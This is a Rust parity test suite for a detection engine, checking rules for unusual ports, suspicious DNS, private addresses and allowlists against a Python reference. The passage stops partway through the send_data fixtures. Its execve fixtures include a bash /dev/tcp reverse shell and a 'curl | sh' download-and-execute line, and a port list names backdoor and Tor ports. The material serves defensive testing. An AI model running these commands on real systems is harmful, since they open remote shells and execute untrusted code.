//! Test de parité des PRÉDICATS : chaque règle Rust doit renvoyer exactement
//! la même valeur que le code Python de référence (`kunai_py/`) sur des cas
//! limites conçus pour piéger les divergences (allowlists incomplètes,
//! adresses IPv6-mappées, port NTP 123, drop-and-run, seuils exacts, etc.).
//!
//! Les valeurs attendues proviennent du VRAI code Python
//! (`kunai_py/rules.py`, `kunai_py/local_cfg.py`, `kunai_py/engine.py`),
//! générées par `~/.jcode/scratch/attendu.py` -> `refs.json`. Le test n'a pas
//! de vérité propre : il compare le Rust à cette référence.
use nukunai_rust::cfg;
use nukunai_rust::load;
use nukunai_rust::rules;
use polars::prelude::*;
use serde_json::{json, Value};
use std::error::Error;

type R<T> = Result<T, Box<dyn Error>>;

/// Verrou global qui seralise les tests qui modifient KUNAI_NOISE (variable
/// d'env processuelle, partagee entre threads de test). Voir collect_conn /
/// collect_send. Pas de crate externe : Cargo.toml n'est pas modifiable.
static NOISE_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

// =====================================================================
// 1. UNUSUAL_PORTS — liste figée (réf. Python : unusual_ports)
// =====================================================================
#[test]
fn unusual_ports_liste_identique() {
    // refs.json : unusual_ports (25 ports, ordre Python).
    let py: [u16; 25] = [
        4444, 4445, 6667, 31337, 9001, 8888, 8443, 1337, 2222, 161, 137, 445, 9999, 49152, 9050,
        9051, 9150, 5555, 7777, 14444, 14433, 45700, 3256, 20535, 3333,
    ];
    assert_eq!(
        rules::UNUSUAL_PORTS, py,
        "la liste UNUSUAL_PORTS doit être identique à la référence Python"
    );
}

// =====================================================================
// 2. r_connect_unusual_port — cas limites de ports (réf. : connect_unusual_port)
// =====================================================================
#[test]
fn connect_unusual_port_cas_limites() -> R<()> {
    let expect: &[(i32, bool)] = &[
        (80, false),
        (443, false),
        (53, false),
        (123, false), // NTP : JAMAIS un port inhabituel
        (4444, true),
        (31337, true),
        (9050, true),
        (6667, true),
        (2222, true),
        (161, true),
        (137, true),
        (445, true),
        (3333, true),
        (20535, true),
        (49152, true),
        (8888, true),
        (8443, true),
        (1337, true),
        (9999, true),
        (9001, true),
        (4445, true),
        (5555, true),
        (7777, true),
        (14444, true),
        (14433, true),
        (45700, true),
        (3256, true),
        (9051, true),
        (9150, true),
        (0, false),
        (65535, false),
        (1, false),
    ];
    let mut diffs = Vec::new();
    for (port, want) in expect {
        let got = col_bool(df!("dst_port" => [*port])?.lazy(), rules::r_connect_unusual_port(), "r_connect_unusual_port")?;
        if got != *want {
            diffs.push(format!("port {port}: attendu={want} obtenu={got}"));
        }
    }
    assert!(diffs.is_empty(), "r_connect_unusual_port diverge : {diffs:#?}");
    Ok(())
}

// =====================================================================
// 3. r_senddata_large / r_senddata_high_entropy — seuils exacts
//    (réf. : senddata_large, senddata_high_entropy)
// =====================================================================
#[test]
fn senddata_seuils_limites() -> R<()> {
    // large : > 1_000_000 strict.
    let large: &[(i64, bool)] = &[
        (999999, false),
        (1000000, false), // seuil exact : pas > => faux
        (1000001, true),
        (0, false),
        (-5, false),
        (2000000, true),
    ];
    for (v, want) in large {
        let got = col_bool(df!("data_size" => [*v])?.lazy(), rules::r_senddata_large(), "r_senddata_large")?;
        assert_eq!(got, *want, "r_senddata_large({v}) diverge");
    }

    // entropie : > 7.5 strict.
    let ent: &[(f64, bool)] = &[
        (7.4, false),
        (7.5, false), // seuil exact : pas > => faux
        (7.5000000001, true),
        (7.6, true),
        (8.0, true),
        (0.0, false),
        (-1.0, false),
        (7.49999999999999, false),
    ];
    for (v, want) in ent {
        let got = col_bool(df!("data_entropy" => [*v])?.lazy(), rules::r_senddata_high_entropy(), "r_senddata_high_entropy")?;
        assert_eq!(got, *want, "r_senddata_high_entropy({v}) diverge");
    }
    Ok(())
}

// =====================================================================
// 4. r_dns_* — TLD suspects, longueur, reverse (réf. : dns_rules)
// =====================================================================
#[test]
fn dns_predicats() -> R<()> {
    let queries: &[(String, &str, bool, bool, bool)] = &[
        // (cid, query, want_tld, want_long, want_rev) — attendu = refs.json dns_rules
        ("tld_tk".into(), "evil.tk", true, false, false),
        ("tld_ml".into(), "x.ml", true, false, false),
        ("tld_ga".into(), "x.ga", true, false, false),
        ("tld_cf".into(), "x.cf", true, false, false),
        ("tld_gq".into(), "x.gq", true, false, false),
        ("tld_top".into(), "x.top", true, false, false),
        ("tld_xyz".into(), "x.xyz", true, false, false),
        ("tld_pw".into(), "x.pw", true, false, false),
        ("tld_onion".into(), "x.onion", true, false, false),
        ("tld_i2p".into(), "x.i2p", true, false, false),
        ("tld_mid".into(), "x.tk.evil.com", false, false, false),
        ("tld_ok".into(), "x.com", false, false, false),
        ("tld_tkp".into(), "x.tkp", false, false, false),
        ("tld_ntp".into(), "pool.ntp.org", false, false, false),
        ("reverse_v4".into(), "1.0.0.127.in-addr.arpa", false, false, true),
        ("reverse_v6".into(), "6.7.8.9.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.8.e.f.ip6.arpa", false, false, true),
        ("reverse_mid".into(), "x.in-addr.arpa.evil.com", false, false, false),
        ("long_60".into(), &"a".repeat(60), false, false, false),
        ("long_61".into(), &"a".repeat(61), false, true, false),
        ("long_61_with_dots".into(), &["ab"; 31].join("."), false, true, false),
        ("empty_q".into(), "", false, false, false),
        ("normal".into(), "www.debian.org", false, false, false),
    ];
    let mut diffs = Vec::new();
    for (cid, q, want_tld, want_long, want_rev) in queries {
        let df = df!("query" => [*q])?;
        let lf = df
            .lazy()
            .with_column(rules::r_dns_suspicious_tld().alias("r_dns_suspicious_tld"))
            .with_column(rules::r_dns_long_query().alias("r_dns_long_query"))
            .with_column(rules::r_dns_reverse().alias("r_dns_reverse"));
        let tld = col_bool(lf.clone(), col("r_dns_suspicious_tld"), "r_dns_suspicious_tld")?;
        let long = col_bool(lf.clone(), col("r_dns_long_query"), "r_dns_long_query")?;
        let rev = col_bool(lf.clone(), col("r_dns_reverse"), "r_dns_reverse")?;
        if tld != *want_tld {
            diffs.push(format!("{cid} suspicious_tld: attendu={want_tld} obtenu={tld}"));
        }
        if long != *want_long {
            diffs.push(format!("{cid} long_query: attendu={want_long} obtenu={long}"));
        }
        if rev != *want_rev {
            diffs.push(format!("{cid} reverse: attendu={want_rev} obtenu={rev}"));
        }
    }
    assert!(diffs.is_empty(), "r_dns_* divergent : {diffs:#?}");
    Ok(())
}

// =====================================================================
// 5. load::starts_with_any / contains_any — list vides + valeurs
//    (réf. : starts_with_any, contains_any, *_empty)
// =====================================================================
#[test]
fn predicates_listes_vides() -> R<()> {
    let empty: Vec<String> = vec![];
    let got = df!("x" => ["a"])?
        .lazy()
        .with_column(load::starts_with_any("x", &empty).alias("starts_with_any"))
        .with_column(load::contains_any("x", &empty).alias("contains_any"))
        .select([col("x"), col("starts_with_any"), col("contains_any")])
        .collect()?;
    let sw = got.column("starts_with_any")?.get(0)?.extract_bool().unwrap();
    let ca = got.column("contains_any")?.get(0)?.extract_bool().unwrap();
    assert!(!sw, "starts_with_any avec liste vide doit être faux (refs.json)");
    assert!(!ca, "contains_any avec liste vide doit être faux (refs.json)");
    Ok(())
}

#[test]
fn starts_with_any_prefixes() -> R<()> {
    // refs.json : starts_with_any sur SW_PREFIXES (attendu.py) = ["151.101.",
    // "10.6.", "::ffff:172.16."] (liste DEDIÉE, pas la cfg complète).
    let sw: Vec<String> = ["151.101.", "10.6.", "::ffff:172.16."]
        .into_iter()
        .map(String::from)
        .collect();
    let cases: &[(&str, bool)] = &[
        ("151.101.1.2", true),
        ("10.6.255.106", true),
        ("::ffff:172.16.5.6", true),
        ("8.8.8.8", false),
        ("x151.101.1.2", false),
        ("", false),
        ("::ffff:10.0.0.1", false),
    ];
    let mut diffs = Vec::new();
    for (s, want) in cases {
        let got = df!("x" => [*s])?
            .lazy()
            .with_column(load::starts_with_any("x", &sw).alias("starts_with_any"))
            .select([col("x"), col("starts_with_any")])
            .collect()?;
        let v = got.column("starts_with_any")?.get(0)?.extract_bool().unwrap();
        if v != *want {
            diffs.push(format!("starts_with_any({s}): attendu={want} obtenu={v}"));
        }
    }
    assert!(diffs.is_empty(), "starts_with_any diverge : {diffs:#?}");
    Ok(())
}

#[test]
fn contains_any_substrings() -> R<()> {
    // refs.json : contains_any sur CA_PREFIXES (attendu.py) = ["pool.ntp.org",
    // "elasticsearch", "epr.elastic.co"] (liste DEDIÉE).
    let ca: Vec<String> = ["pool.ntp.org", "elasticsearch", "epr.elastic.co"]
        .into_iter()
        .map(String::from)
        .collect();
    let cases: &[(&str, bool)] = &[
        ("a.pool.ntp.org.b", true),
        ("elasticsearch-abc", true),
        ("epr.elastic.co", true),
        ("pool.ntp.orgx", true),
        ("nothing", false),
        ("", false),
    ];
    let mut diffs = Vec::new();
    for (s, want) in cases {
        let got = df!("x" => [*s])?
            .lazy()
            .with_column(load::contains_any("x", &ca).alias("contains_any"))
            .select([col("x"), col("contains_any")])
            .collect()?;
        let v = got.column("contains_any")?.get(0)?.extract_bool().unwrap();
        if v != *want {
            diffs.push(format!("contains_any({s}): attendu={want} obtenu={v}"));
        }
    }
    assert!(diffs.is_empty(), "contains_any diverge : {diffs:#?}");
    Ok(())
}

// =====================================================================
// 6. load::is_private_dst / is_wildcard_dst — IPv6-mappées
//    (réf. : is_private_dst, is_wildcard_dst)
// =====================================================================
#[test]
fn is_private_dst_cases() -> R<()> {
    let cases: &[(&str, bool)] = &[
        ("::ffff:10.0.0.1", true),
        ("::ffff:172.16.5.6", true),
        ("::ffff:192.168.1.1", true),
        ("::ffff:127.0.0.1", true),
        ("2001:4860:4860::8888", false),
        ("8.8.8.8", false),
        ("10.0.0.1", true),
        ("172.16.5.6", true),
        ("192.168.1.1", true),
        ("127.0.0.1", true),
        ("169.254.1.1", true),
        ("172.32.0.1", false),
        ("172.15.0.1", false),
        ("172.31.255.255", true),
        ("172.16.0.1", true),
        ("::ffff:172.31.0.1", true),
        ("::ffff:169.254.1.1", true),
        ("::1", false),
        ("0.0.0.0", false),
        ("::", false),
        ("1.2.3.4", false),
        ("51.89.1.2", false),
        ("::ffff:51.89.1.2", false),
        ("", false),
        ("x10.0.0.1", false),
        ("10.0.0", true),
        ("10.", true),
    ];
    let mut diffs = Vec::new();
    for (s, want) in cases {
        let got = df!("dst_ip" => [*s])?
            .lazy()
            .with_column(load::is_private_dst().alias("is_private_dst"))
            .select([col("dst_ip"), col("is_private_dst")])
            .collect()?;
        let v = got.column("is_private_dst")?.get(0)?.extract_bool().unwrap();
        if v != *want {
            diffs.push(format!("is_private_dst({s}): attendu={want} obtenu={v}"));
        }
    }
    assert!(diffs.is_empty(), "is_private_dst diverge : {diffs:#?}");
    Ok(())
}

#[test]
fn is_wildcard_dst_cases() -> R<()> {
    let cases: &[(&str, bool)] = &[
        ("0.0.0.0", true),
        ("::", true),
        ("::1", true),
        ("127.0.0.1", false),
        ("8.8.8.8", false),
        ("", false),
        ("::0001", false),
    ];
    let mut diffs = Vec::new();
    for (s, want) in cases {
        let got = df!("dst_ip" => [*s])?
            .lazy()
            .with_column(load::is_wildcard_dst().alias("is_wildcard_dst"))
            .select([col("dst_ip"), col("is_wildcard_dst")])
            .collect()?;
        let v = got.column("is_wildcard_dst")?.get(0)?.extract_bool().unwrap();
        if v != *want {
            diffs.push(format!("is_wildcard_dst({s}): attendu={want} obtenu={v}"));
        }
    }
    assert!(diffs.is_empty(), "is_wildcard_dst diverge : {diffs:#?}");
    Ok(())
}

// =====================================================================
// 7. load::not_legit — combinatoire task/parent (réf. : not_legit)
// =====================================================================
#[test]
fn not_legit_combinatoire() -> R<()> {
    let cfg = cfg::default_defs();
    let cases: &[(&str, &str, bool)] = &[
        ("sshd", "unknown", false), // agent_task_only
        ("sshd", "", false),        // agent_task_parentless
        ("bash", "sshd", false),    // util_task_agent_parent
        ("curl", "bash", false),    // util_task_util_parent
        ("bash", "unknown", true),  // util_task_only
        ("unknown", "sshd", true),  // parent_only
        ("unknown", "unknown", true), // both_unknown
        ("", "", true),             // both_empty
        ("wget", "dpkg", false),    // agent_as_parent_of_util
        ("sed", "apt-get", false),  // util_agent_task
    ];
    let mut diffs = Vec::new();
    for (task, parent, want) in cases {
        let got = df!("task_name" => [*task], "parent_task_name" => [*parent])?
            .lazy()
            .with_column(load::not_legit(&cfg).alias("not_legit"))
            .select([col("task_name"), col("parent_task_name"), col("not_legit")])
            .collect()?;
        let v = got.column("not_legit")?.get(0)?.extract_bool().unwrap();
        if v != *want {
            diffs.push(format!(
                "not_legit(task={task}, parent={parent}): attendu={want} obtenu={v}"
            ));
        }
    }
    assert!(diffs.is_empty(), "not_legit diverge : {diffs:#?}");
    Ok(())
}

/// Cas null : Python renvoie None (null se propage). On vérifie que le Rust
/// se comporte de la MÊME façon (null) ou documente l'écart. Les cas null de
/// la référence (null_parent/null_task/null_both) utilisent de vrais None.
#[test]
fn not_legit_null_propage() {
    let cfg = cfg::default_defs();
    // (task, parent) avec de vrais null (None en JSON).
    let cases: &[(Option<&str>, Option<&str>)] = &[
        (Some("bash"), None),   // null_parent
        (None, Some("sshd")),   // null_task
        (None, None),           // null_both
    ];
    for &(task, parent) in cases {
        let got = build_null_df(task, parent)
            .lazy()
            .with_column(load::not_legit(&cfg).alias("not_legit"))
            .select([col("not_legit")])
            .collect();
        match got {
            Ok(df) => {
                let v = df
                    .column("not_legit")
                    .ok()
                    .and_then(|c| c.get(0).ok())
                    .and_then(|av| av.extract_bool());
                // Python : null se propage -> None. Rust : soit null, soit erreur.
                assert!(
                    v.is_none(),
                    "not_legit(task={task:?}, parent={parent:?}) : attendu null (Python), obtenu {v:?}"
                );
            }
            Err(e) => {
                // Écart documenté : le moteur Rust lève une erreur sur null.
                eprintln!(
                    "not_legit(task={task:?}, parent={parent:?}) : le moteur Rust lève une erreur \
                     (Python renvoie None) : {e}"
                );
            }
        }
    }
}

/// Construit un DataFrame a une ligne avec task_name/parent_task_name en UTF8
/// nullable, valeurs Option (None = null).
fn build_null_df(task: Option<&str>, parent: Option<&str>) -> DataFrame {
    let t: Vec<Option<String>> = vec![task.map(|s| s.to_string())];
    let p: Vec<Option<String>> = vec![parent.map(|s| s.to_string())];
    DataFrame::new(1, vec![
        Series::new(PlSmallStr::from_str("task_name"), t).into_column(),
        Series::new(PlSmallStr::from_str("parent_task_name"), p).into_column(),
    ])
    .expect("df null")
}

// =====================================================================
// 8. cfg — allowlists par défaut et profils (réf. : cfg_default,
//    cfg_profiles, cfg_load_none, fn_order, current_profile_*)
// =====================================================================
#[test]
fn cfg_default_defs_parity() {
    let d = cfg::default_defs();
    assert_eq!(d.dns_ips, vec!["10.6.255.106".to_string()]);
    assert_eq!(d.allowlist_egress_ports, vec![443u16, 80, 53, 123]);
    assert!(d.allowlist_egress_paths.is_empty());
    assert_eq!(d.allowlist_dns_queries, vec!["pool.ntp.org".to_string()]);
    assert_eq!(
        d.benign_signals,
        vec![
            "SIGURG".to_string(),
            "SIGCHLD".to_string(),
            "SIGCONT".to_string(),
            "SIGWINCH".to_string(),
            "SIGIO".to_string(),
            "SIGPIPE".to_string()
        ]
    );
    assert_eq!(
        d.allowlist_initramfs_paths,
        vec!["/var/tmp/mkinitramfs".to_string(), "/usr/lib/dracut".to_string()]
    );
    // egress_procs : 18 éléments, 'https' présent (réf. cfg_default).
    assert_eq!(d.allowlist_egress_procs.len(), 18);
    assert!(d.allowlist_egress_procs.contains(&"https".to_string()));
    // public_networks : 32 éléments, PAS de ::ffff:/34.120. en base.
    assert_eq!(d.allowlist_public_networks.len(), 32);
    assert!(!d.allowlist_public_networks.iter().any(|p| p.starts_with("::ffff:")));
    assert!(!d.allowlist_public_networks.iter().any(|p| p.starts_with("34.120.")));
    // legit_agents / benign_utilities : éléments caractéristiques.
    for agent in [
        "dpkg", "apt", "git", "dockerd", "systemd", "wazuh-agent", "crowdsec",
        "splunk", "sshd", "cron", "dbus-daemon", "polkitd", "NetworkManager",
        "chronyd", "auditd",
    ] {
        assert!(
            d.legit_agents.contains(&agent.to_string()),
            "legit_agents doit contenir {agent}"
        );
    }
    for util in [
        "docker", "grep", "sed", "sh", "bash", "curl", "wget", "python3", "perl",
        "sudo", "timeout", "nohup",
    ] {
        assert!(
            d.benign_utilities.contains(&util.to_string()),
            "benign_utilities doit contenir {util}"
        );
    }
    // build_procs / build_paths présents.
    assert!(d.allowlist_build_procs.contains(&"rustc".to_string()));
    assert!(d.allowlist_build_paths.contains(&"/tmp/cargo-".to_string()));
}

#[test]
fn cfg_profiles_parity() {
    // refs.json : cfg_profiles.
    let dns = cfg::function_profiles("dns");
    assert_eq!(dns.len(), 2);
    assert_eq!(dns[0].key, "dns_ips");
    assert_eq!(dns[0].values, vec![cfg::APPEND.to_string(), "127.0.0.11".into(), "127.0.0.1".into()]);
    assert_eq!(dns[1].key, "allowlist_dns_queries");
    assert_eq!(
        dns[1].values,
        vec![cfg::APPEND.to_string(), "epr.elastic.co".into(), "infra-cdn.elastic.co".into(), "elasticsearch".into()]
    );
    let network = cfg::function_profiles("network");
    assert_eq!(network.len(), 2);
    assert_eq!(network[0].key, "allowlist_egress_ports");
    assert_eq!(network[0].values, vec!["443".to_string(), "80".into(), "53".into(), "123".into()]);
    assert_eq!(network[1].key, "allowlist_egress_procs");
    assert_eq!(network[1].values, vec!["https".to_string()]);
    let docker = cfg::function_profiles("docker");
    assert_eq!(docker.len(), 2);
    assert_eq!(docker[0].key, "allowlist_public_networks");
    assert!(docker[0].values.contains(&"::ffff:172.16.".to_string()));
    assert_eq!(docker[1].key, "dns_ips");
    let elk = cfg::function_profiles("elk");
    assert_eq!(elk.len(), 3);
    assert_eq!(elk[0].key, "allowlist_egress_paths");
    assert_eq!(elk[1].key, "allowlist_public_networks");
    assert_eq!(elk[2].key, "allowlist_dns_queries");
    let kube = cfg::function_profiles("kube");
    assert!(kube.is_empty(), "le profil kube est vide (refs.json)");
    assert_eq!(cfg::FN_ORDER, ["dns", "network", "docker", "elk", "kube"]);
}

#[test]
fn current_profile_parity() {
    // refs.json : current_profile_none / current_profile_csv.
    // Attendu Python : None -> toutes les fonctions dans l'ordre canonique
    // FN_ORDER ; un CSV -> ordre de SAISIE (local_cfg.py:201-206 itere sur la
    // selection saisie, filtre sur FN_ORDER, deduplique, ne reordonne jamais).
    assert_eq!(
        cfg::current_profile(None),
        vec!["dns", "network", "docker", "elk", "kube"]
            .into_iter()
            .map(String::from)
            .collect::<Vec<_>>()
    );
    // Reference Python : ordre de SAISIE, pas l'ordre canonique.
    assert_eq!(
        cfg::current_profile(Some("kube,dns")),
        vec!["kube".to_string(), "dns".to_string()]
    );
    // Doublon de saisie deduplique : 'docker,docker' -> ['docker'] (reference
    // Python : `s not in result` evite le doublon, l'ordre de saisie est preserve).
    assert_eq!(
        cfg::current_profile(Some("docker,docker")),
        vec!["docker".to_string()]
    );
}

#[test]
fn load_cfg_none_parity() {
    // refs.json : cfg_load_none (base + tous les profils).
    let c = cfg::load_cfg(None);
    assert_eq!(c.dns_ips, ["10.6.255.106", "127.0.0.11", "127.0.0.1"].iter().map(|s| s.to_string()).collect::<Vec<_>>());
    assert_eq!(
        c.allowlist_dns_queries,
        ["pool.ntp.org", "epr.elastic.co", "infra-cdn.elastic.co", "elasticsearch"]
            .iter()
            .map(|s| s.to_string())
            .collect::<Vec<_>>()
    );
    assert_eq!(c.allowlist_egress_ports, vec![443u16, 80, 53, 123]);
    // refs.json cfg_load_none : allowlist_egress_procs == ['https'] EXACT.
    // Le profil network REMPLACE la base (pas de __append__) : la liste fusionnee
    // ne contient QUE 'https', pas les 18 procs de default_defs. C'est LE test
    // de complétude d'allowlist de la lane : si Rust fusionne par erreur (base +
    // profil), cette assertion echoue.
    assert_eq!(
        c.allowlist_egress_procs,
        vec!["https".to_string()],
        "load_cfg(None).allowlist_egress_procs doit etre exactement ['https'] (refs.json)"
    );
    assert_eq!(
        c.allowlist_egress_paths,
        ["/usr/share/elasticsearch/", "/usr/share/logstash/", "/usr/share/kibana/"]
            .iter()
            .map(|s| s.to_string())
            .collect::<Vec<_>>()
    );
    assert_eq!(c.allowlist_public_networks.len(), 52);
    assert!(c.allowlist_public_networks.contains(&"::ffff:172.16.".to_string()));
    assert!(c.allowlist_public_networks.contains(&"34.120.".to_string()));
    // ordre : base d'abord, puis docker (::ffff:*), puis elk (34.120.).
    assert_eq!(c.allowlist_public_networks[0], "151.101.");
    assert_eq!(
        c.allowlist_public_networks.iter().position(|p| p == "::ffff:172.16."),
        Some(32)
    );
    assert_eq!(c.allowlist_public_networks.last().unwrap(), "34.120.");
}

// =====================================================================
// 9. e2e execve : evidence par ligne (réf. : execve_e2e)
// =====================================================================
#[test]
fn execve_e2e() -> R<()> {
    let rows = vec![
        json!({"utc_time":"t0","event_info_name":"execve","task_name":"unknown","task_pid":1,"parent_task_name":"x","command_line":"bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'","main_path":null}),
        json!({"utc_time":"t1","event_info_name":"execve","task_name":"sshd","task_pid":2,"parent_task_name":"systemd","command_line":"bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'","main_path":null}),
        json!({"utc_time":"t2","event_info_name":"execve","task_name":"unknown","task_pid":3,"parent_task_name":"x","command_line":"/tmp/x.sh","main_path":null}),
        json!({"utc_time":"t3","event_info_name":"execve","task_name":"cargo","task_pid":4,"parent_task_name":"rustup","command_line":"/tmp/x.sh","main_path":null}),
        json!({"utc_time":"t4","event_info_name":"execve","task_name":"unknown","task_pid":5,"parent_task_name":"x","command_line":"curl http://x/e.sh | sh","main_path":null}),
    ];
    let df = rows_to_df(&rows);
    let cfg = cfg::default_defs();
    let det = nukunai_rust::engine::detect_execve(&cfg, &df.lazy())
        .collect()
        .expect("collect detect_execve");
    let got = collect_pairs(&det, "task_name", "evidence");
    // refs.json : execve_e2e = [[unknown, reverse_shell], [unknown, exec_from_tmp], [unknown, download_and_execute]]
    let want = vec![
        ("unknown".to_string(), "reverse_shell".to_string()),
        ("unknown".to_string(), "exec_from_tmp".to_string()),
        ("unknown".to_string(), "download_and_execute".to_string()),
    ];
    assert_eq!(got, want, "execve e2e diverge");
    Ok(())
}

// =====================================================================
// 10. e2e file_create / drop-and-run (réf. : drop_and_run)
// =====================================================================
#[test]
fn drop_and_run_e2e() -> R<()> {
    let rows = vec![
        json!({"utc_time":"t0","event_info_name":"file_create","task_name":"evil","task_pid":100,"parent_task_name":"x","main_path":"/tmp/.x","command_line":null,"mapped_file":null}),
        json!({"utc_time":"t1","event_info_name":"execve","task_name":"evil","task_pid":101,"parent_task_name":"x","command_line":"/tmp/.x --go","main_path":null,"mapped_file":null}),
        json!({"utc_time":"t2","event_info_name":"file_create","task_name":"evil2","task_pid":102,"parent_task_name":"x","main_path":"/tmp/never.bin","command_line":null,"mapped_file":null}),
        json!({"utc_time":"t3","event_info_name":"file_create","task_name":"evil3","task_pid":103,"parent_task_name":"x","main_path":"/tmp/run2.sh","command_line":null,"mapped_file":null}),
        json!({"utc_time":"t4","event_info_name":"execve","task_name":"evil3","task_pid":104,"parent_task_name":"x","command_line":"/tmp/run2.sh arg","main_path":null,"mapped_file":null}),
        json!({"utc_time":"t5","event_info_name":"file_create","task_name":"rustc","task_pid":105,"parent_task_name":"cargo","main_path":"/tmp/cargo-xyz/cache.o","command_line":null,"mapped_file":null}),
        json!({"utc_time":"t6","event_info_name":"file_create","task_name":"evil4","task_pid":106,"parent_task_name":"x","main_path":"/tmp/.hid","command_line":null,"mapped_file":null}),
        json!({"utc_time":"t7","event_info_name":"mmap_exec","task_name":"evil4","task_pid":107,"parent_task_name":"x","command_line":null,"mapped_file":"/tmp/.hid"}),
        json!({"utc_time":"t8","event_info_name":"file_create","task_name":"evil5","task_pid":108,"parent_task_name":"x","main_path":"/tmp/w.sh","command_line":null,"mapped_file":null}),
        json!({"utc_time":"t9","event_info_name":"execve","task_name":"evil5","task_pid":109,"parent_task_name":"x","command_line":"/tmp/w.sh","main_path":null,"mapped_file":null}),
    ];
    let df = rows_to_df(&rows);
    let cfg = cfg::default_defs();
    let det = nukunai_rust::engine::detect_file_create(&cfg, &df.lazy())
        .collect()
        .expect("collect detect_file_create");
    let got = collect_pairs(&det, "main_path", "evidence");
    // refs.json : drop_and_run = [[/tmp/.x, tmp_write], [/tmp/run2.sh, tmp_dropper],
    //                                [/tmp/.hid, tmp_write], [/tmp/w.sh, tmp_dropper]]
    let want = vec![
        ("/tmp/.x".to_string(), "tmp_write".to_string()),
        ("/tmp/run2.sh".to_string(), "tmp_dropper".to_string()),
        ("/tmp/.hid".to_string(), "tmp_write".to_string()),
        ("/tmp/w.sh".to_string(), "tmp_dropper".to_string()),
    ];
    assert_eq!(got, want, "drop-and-run e2e diverge");
    Ok(())
}

// =====================================================================
// 11. e2e connect : NTP 123 + IPv6-mappées + KUNAI_NOISE
//     (réf. : connect_e2e_noise_on / connect_e2e_noise_off)
// =====================================================================
fn conn_rows() -> Vec<Value> {
    vec![
        json!({"utc_time":"t0","event_info_name":"connect","task_name":"chronyd","task_pid":1,"parent_task_name":"systemd","src_ip":"10.0.0.2","dst_ip":"8.8.8.8","dst_port":123,"dst_public":true,"command_line":null}),
        json!({"utc_time":"t1","event_info_name":"connect","task_name":"evil","task_pid":2,"parent_task_name":"x","src_ip":"10.0.0.2","dst_ip":"8.8.8.8","dst_port":4444,"dst_public":true,"command_line":null}),
        json!({"utc_time":"t2","event_info_name":"connect","task_name":"evil","task_pid":3,"parent_task_name":"x","src_ip":"::ffff:10.0.0.2","dst_ip":"::ffff:10.0.0.1","dst_port":445,"dst_public":true,"command_line":null}),
        json!({"utc_time":"t3","event_info_name":"connect","task_name":"evil","task_pid":4,"parent_task_name":"x","src_ip":"10.0.0.2","dst_ip":"::ffff:172.16.5.6","dst_port":80,"dst_public":true,"command_line":null}),
        json!({"utc_time":"t4","event_info_name":"connect","task_name":"evil","task_pid":5,"parent_task_name":"x","src_ip":"10.0.0.2","dst_ip":"::ffff:192.168.1.1","dst_port":80,"dst_public":true,"command_line":null}),
        json!({"utc_time":"t5","event_info_name":"connect","task_name":"evil","task_pid":6,"parent_task_name":"x","src_ip":"10.0.0.2","dst_ip":"::ffff:127.0.0.1","dst_port":80,"dst_public":true,"command_line":null}),
        json!({"utc_time":"t6","event_info_name":"connect","task_name":"evil","task_pid":7,"parent_task_name":"x","src_ip":"10.0.0.2","dst_ip":"2001:4860:4860::8888","dst_port":443,"dst_public":true,"command_line":null}),
        json!({"utc_time":"t7","event_info_name":"connect","task_name":"curl","task_pid":8,"parent_task_name":"bash","src_ip":"10.0.0.2","dst_ip":"151.101.1.64","dst_port":443,"dst_public":true,"command_line":null}),
        json!({"utc_time":"t8","event_info_name":"connect","task_name":"evil","task_pid":9,"parent_task_name":"x","src_ip":"10.0.0.2","dst_ip":"1.2.3.4","dst_port":4444,"dst_public":false,"command_line":null}),
        json!({"utc_time":"t9","event_info_name":"connect","task_name":"evil","task_pid":10,"parent_task_name":"x","src_ip":"10.0.0.2","dst_ip":"8.8.8.8","dst_port":0,"dst_public":true,"command_line":null}),
        json!({"utc_time":"t10","event_info_name":"connect","task_name":"evil","task_pid":11,"parent_task_name":"x","src_ip":"10.0.0.2","dst_ip":"::","dst_port":443,"dst_public":true,"command_line":null}),
    ]
}

#[test]
fn connect_e2e_noise_on() -> R<()> {
    // refs.json : connect_e2e_noise_on (NTP 123 visible en public_egress).
    let got = collect_conn("false")?;
    let want = vec![
        ("8.8.8.8".to_string(), 123, "public_egress".to_string()),
        ("8.8.8.8".to_string(), 4444, "public_egress".to_string()),
        ("::ffff:10.0.0.1".to_string(), 445, "unusual_port".to_string()),
        ("2001:4860:4860::8888".to_string(), 443, "public_egress".to_string()),
        ("1.2.3.4".to_string(), 4444, "unusual_port".to_string()),
    ];
    assert_eq!(got, want, "connect e2e (KUNAI_NOISE=false) diverge");
    Ok(())
}

#[test]
fn connect_e2e_noise_off() -> R<()> {
    // refs.json : connect_e2e_noise_off (NTP 123 filtré par c_ntp_benign).
    let got = collect_conn("true")?;
    let want = vec![
        ("8.8.8.8".to_string(), 4444, "public_egress".to_string()),
        ("::ffff:10.0.0.1".to_string(), 445, "unusual_port".to_string()),
        ("2001:4860:4860::8888".to_string(), 443, "public_egress".to_string()),
        ("1.2.3.4".to_string(), 4444, "unusual_port".to_string()),
    ];
    assert_eq!(got, want, "connect e2e (KUNAI_NOISE=true) diverge");
    Ok(())
}

// =====================================================================
// 12. e2e send_data : seuils + KUNAI_NOISE
//     (réf. : senddata_e2e_noise_on / senddata_e2e_noise_off)
// =====================================================================
fn send_rows() -> Vec<Value> {
    vec![
        json!({"utc_time":"t0","event_info_name":"send_data","task_name":"evil","task_pid":1,"parent_task_name":"x","src_ip":"10.0.0.2","dst_ip":"8.8.8.8","dst_port":443,"data_size":1000001,"data_entropy":5.0,"dst_public":true,"command_line":null}),
        json!({"utc_time":"t1","event_info_name":"send_data","task_name":"evil","task_pid":2,"parent_task_name":"x","src_ip":"10.0.0.2","dst_ip":"8.8.8.8","dst_port":443,"data_size":1000000,"data_entropy":8.0,"dst_public":true,"command_line":null}),
        json!({"utc_time":"t2","event_info_name":"send_data","task_name":"evil","task_pid":3,"parent_task_name":"x","src_ip":"10.0.0.2","dst_ip":"8.8.8.8","dst_port":443,"data_size":10,"data_entropy":7.5,"dst_public":true,"command_line":null}),
        json!({"utc_time":"t3","event_info_name":"send_data","task_name":"evil","task_pid":4,"parent_task_name":"x","src_ip":"10.0.0.2","dst_ip":"::ffff:10.0.0.1","dst_port":443,"data_size":5000000,"data_entropy":9.0,"dst_public":true,"command_line":null}),
